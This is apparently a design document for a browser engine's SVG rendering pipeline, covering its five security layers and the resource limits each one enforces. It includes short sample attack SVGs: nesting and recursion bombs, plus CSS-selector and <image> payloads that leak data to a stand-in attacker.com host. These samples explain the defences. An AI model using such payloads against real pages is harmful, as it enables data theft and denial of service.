## SVG rendering pipeline & security layers

```mermaid
flowchart TD
    IN(["SVG document"]) -->|"SVG text (XML)"| SEC1["<b>XML input validation</b>"]
    SEC1 -->|"no"| WARN1["⚠ block & log"]
    SEC1 -->|"yes"| PARSE

    PARSE["<b>1. Parse</b> — script thread<br/>xml5ever — text → DOM tree"]
    PARSE -->|"DOM tree"| SEC2["<b>CSS injection guard</b>"]
    SEC2 -->|"no"| WARN2["⚠ block & log"]
    SEC2 -->|"yes"| STYLE

    STYLE["<b>2. Style</b> — layout thread<br/>Stylo — CSS cascade → computed styles"]
    STYLE -->|"styled elements"| SEC4["<b>Expansion & geometry limits</b>"]
    SEC4 -->|"no"| WARN4["⚠ block & log"]
    SEC4 -->|"yes"| BUILD

    BUILD["<b>4. Build</b> — layout thread<br/>layout::svg — build svgRenderTree"]
    BUILD -->|"SVG render tree"| SEC5["<b>Render safety guard</b>"]
    SEC5 -->|"no"| WARN5["⚠ block & log"]
    SEC5 -->|"yes"| RENDER

    RENDER["<b>5. Render</b> — layout thread<br/>servo_svg"]
    RENDER -->|"display list commands"| BACKEND

    BACKEND["<b>6. Render Service Backend</b>"]

    STYLE -->|"font / CSS request"| SEC3["<b>Fetch allowlist</b>"]
    BUILD -->|"image request"| SEC3
    SEC3 -->|"yes"| FETCH
    SEC3 -->|"no"| WARN3["⚠ block & log"]

    FETCH["<b>3. Fetch</b> — net thread<br/>net — load images, fonts, stylesheets"]
    FETCH -->|"stylesheets, fonts"| STYLE
    FETCH -->|"decoded images"| BUILD

    classDef stage fill:#dbeafe,stroke:#93c5fd,color:#1e3a8a;
    classDef guard fill:#93c5fd,stroke:#2563eb,color:#172554;
    classDef warn fill:#fecaca,stroke:#ef4444,color:#7f1d1d;

    class PARSE,STYLE,BUILD,RENDER,BACKEND,FETCH stage;
    class SEC1,SEC2,SEC3,SEC4,SEC5 guard;
    class WARN1,WARN2,WARN3,WARN4,WARN5 warn;
```

The five layers defend against three kinds of attack:

1. **Resource exhaustion** — wastes CPU, memory, or stack until the engine
   hangs or crashes (DoS). Elements: nested `<g>`/`<svg>`, `<use>`,
   `<pattern>`, entity expansion.
2. **Data exfiltration** — steals readable data and leaks it to an attacker
   server. Element: `<style>` (CSS attribute-selector leak).
3. **Unauthorized remote fetch** — loads a resource (`<image>`, `@import`,
   `@font-face`) from an origin the document's Content Security Policy (CSP)
   does not allow.

The same category can appear at more than one stage: layers 1, 4 and 5 all
defend against resource exhaustion, while data exfiltration is guarded at
layer 2 and unauthorized remote fetch at layer 3.

### XML input validation (Stage 1 — Parse)
**Category:** resource exhaustion — deep nesting
**Example:**
```svg
<svg><g><g><g> <!-- …100,000 nested <g>… --> </g></g></g></svg>
```
**Solution:** blocks XXE and entity-expansion bombs, and limits nesting depth
and element count during tokenization.

| Name | Value | File | What it does |
| --- | --- | --- | --- |
| `MAX_PARSE_ELEMENT_COUNT` | `10_000_000` | `components/script/dom/servoparser/mod.rs` | Caps the number of elements created during tokenization; inserts past the cap are dropped |
| `MAX_PARSE_DEPTH` | `512` | `components/script/dom/servoparser/mod.rs` | Caps nesting depth during tokenization (matches Chromium's `kMaximumHTMLParserDOMTreeDepth`) |

### CSS injection guard (Stage 2 — Style)
**Category:** data exfiltration — CSS attribute-selector leak
**Example:**
```svg
<svg><style>
  input[value^="a"] { background: url(https://attacker.com/?v=a); }
</style></svg>
```
**Solution:** blocks injected SVG `<style>` from reading host-document data via
attribute selectors + `url()`.

### Fetch allowlist (Stage 3 — Fetch)
**Category:** unauthorized remote fetch
**Example:**
```svg
<svg>
  <!-- blocked by: Content-Security-Policy: img-src 'self' -->
  <image href="https://attacker.com/collect?d=SECRET" width="1" height="1"/>
</svg>
```
**Solution:** the engine checks every fetch against the document's Content
Security Policy (CSP) before sending it. A URL not allowed by the policy, like
`attacker.com`, is dropped before the request leaves the process, so no
`<image>`, `@import`, or `@font-face` fetch can leak data to it.

### Expansion & geometry limits (Stage 4 — Build)
**Category:** resource exhaustion — `<use>` mutual recursion
**Example:**
```svg
<svg><g id="l1"><use href="#l2"/></g><g id="l2"><use href="#l1"/></g></svg>
```
**Solution:** limits `<use>` fan-out and extreme `viewBox`, blur, path, and
stroke values before the render tree is built.

| Name | Value | File | What it does |
| --- | --- | --- | --- |
| `MAX_USE_DEPTH` | `64` | `components/layout/svg/builder/resolve.rs` | Caps `<use>` reference depth, breaking mutual recursion |
| `MAX_TOTAL_NODES` | `1_000_000` | `components/layout/svg/builder/resolve.rs` | Caps the total nodes the SVG builder may expand, bounding fan-out |
| `MAX_VIEWPORT_DIMENSION` | `1.0e7` | `components/layout/svg/limits.rs` | Max `viewBox`/viewport width or height in user units |
| `MAX_PATH_SEGMENTS` | `1_000_000` | `components/layout/svg/limits.rs` | Max `d` path segments; larger paths render nothing |
| `MAX_POINTS` | `1_000_000` | `components/layout/svg/limits.rs` | Max coordinate pairs in a `points` list; extras dropped |
| `MAX_STROKE_WIDTH` | `1.0e5` | `components/layout/svg/limits.rs` | Max stroke width in user units |
| `MAX_MITER_LIMIT` | `1000.0` | `components/layout/svg/limits.rs` | Max `stroke-miterlimit` |
| `MAX_DASH_COUNT` | `1024` | `components/layout/svg/limits.rs` | Max `stroke-dasharray` entries; extras dropped |
| `MAX_DASH_LENGTH` | `1.0e7` | `components/layout/svg/limits.rs` | Max magnitude of a dash length or offset |
| `MAX_STD_DEVIATION` | `1024.0` | `components/layout/svg/limits.rs` | Max `feGaussianBlur`/`feDropShadow` `stdDeviation` |

### Render safety guard (Stage 5 — Render)
**Category:** resource exhaustion — self-referencing pattern
**Example:**
```svg
<svg><pattern id="p" width="10" height="10"><rect width="10" height="10" fill="url(#p)"/></pattern>
<rect width="100" height="100" fill="url(#p)"/></svg>
```
**Solution:** validates geometry and text and limits self-referencing patterns
before drawing, so crafted input can't crash the renderer or execute code.

| Name | Value | File | What it does |
| --- | --- | --- | --- |
| `MAX_PAINT_SERVER_DEPTH` | `32` | `components/svg/render/renderer/render_trait.rs` | Caps recursive paint-server (gradient/pattern) reference depth, breaking cycles |
| `MAX_MASK_DEPTH` | `16` | `components/svg/render/effects/mask.rs` | Caps nested `<mask>` resolution depth |
